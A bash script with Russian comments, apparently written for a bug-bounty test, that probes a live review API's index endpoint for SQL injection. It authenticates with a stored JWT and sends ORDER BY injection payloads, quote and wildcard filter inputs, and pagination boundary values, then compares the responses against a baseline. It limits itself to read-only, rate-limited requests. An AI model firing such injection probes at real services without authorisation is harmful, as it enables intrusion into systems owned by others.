#!/usr/bin/env bash
# sqli_probe.sh — Шаг 4: инъекции в review/index (ORDER BY + фильтры).
#
# Только ЧТЕНИЕ. Никаких UNION-выгрузок, никаких sleep/benchmark (это нагрузка).
# Метод: сравнение с baseline. Признак инъекции — 500/изменение поведения
# при валидном синтаксисе и нормальный ответ при заведомо ложном условии.
#
# 1 RPS. ~14 запросов.
#
# Usage: bash _tools/sqli_probe.sh   (читать ./.ai-out/sqli.log)
set -u
cd "$(dirname "$0")/.." || exit 1
set -a; . ./.env; set +a

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
T1="$MR_ACC1_JWT"
F1=96978
PAUSE=1.0

q() { # q <label> <query-string>
  local label="$1" qs="$2" code size body
  curl -s -m 30 -g -H "Authorization: Bearer $T1" -H "$H_BB" \
    "$API/review/index?$qs" -o /tmp/sq.json -w '%{http_code} %{size_download}' > /tmp/sq.meta
  read -r code size < /tmp/sq.meta
  printf -- '%-42s http=%-4s bytes=%-6s ' "$label" "$code" "$size"
  printf '%s\n' "$(head -c 150 /tmp/sq.json)"
  sleep $PAUSE
}

echo "=== SQLi PROBE review/index $(date -Is) ==="
echo "baseline firm=$F1 (свой отзыв 13386107 на месте)"

echo
echo "### A. baseline — валидные sort"
q "A1 sort=+id"            "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&sort=%2Bid"
q "A2 sort=-id"            "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&sort=-id"
q "A3 sort=+date_create"   "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&sort=%2Bdate_create"

echo
echo "### B. sort — инъекционные конструкции (валидный SQL, должен дать иной порядок/ошибку)"
q "B1 sort=id,1"           "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&sort=id%2C1"
q "B2 sort=(select 1)"     "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&sort=%28select%201%29"
q "B3 sort=id--"           "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&sort=id--"
q "B4 sort=id'"            "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&sort=id%27"
q "B5 sort=rand()"         "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&sort=rand%28%29"
q "B6 sort=несущ_поле"     "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&sort=nosuchfield"

echo
echo "### C. фильтр username — кавычка / wildcard"
q "C1 username=ACC1 Owner Test" "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&ReviewSearch%5Busername%5D=ACC1%20Owner%20Test"
q "C2 username='"                "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&ReviewSearch%5Busername%5D=%27"
q "C3 username=%%"               "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&ReviewSearch%5Busername%5D=%25"
q "C4 username=_ (wildcard)"     "page=1&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1&ReviewSearch%5Busername%5D=_"

echo
echo "### D. пагинация — границы"
q "D1 per-page=9999"       "page=1&per-page=9999&ReviewSearch%5Bfirm_id%5D=$F1"
q "D2 per-page=-1"         "page=1&per-page=-1&ReviewSearch%5Bfirm_id%5D=$F1"
q "D3 page=0"              "page=0&per-page=5&ReviewSearch%5Bfirm_id%5D=$F1"

echo
echo "=== END ==="
echo "SQLi-признак: 500 или иной объём ТОЛЬКО на инъекционных вариантах,"
echo "при нормальном ответе на A* и на заведомо неверном B6."
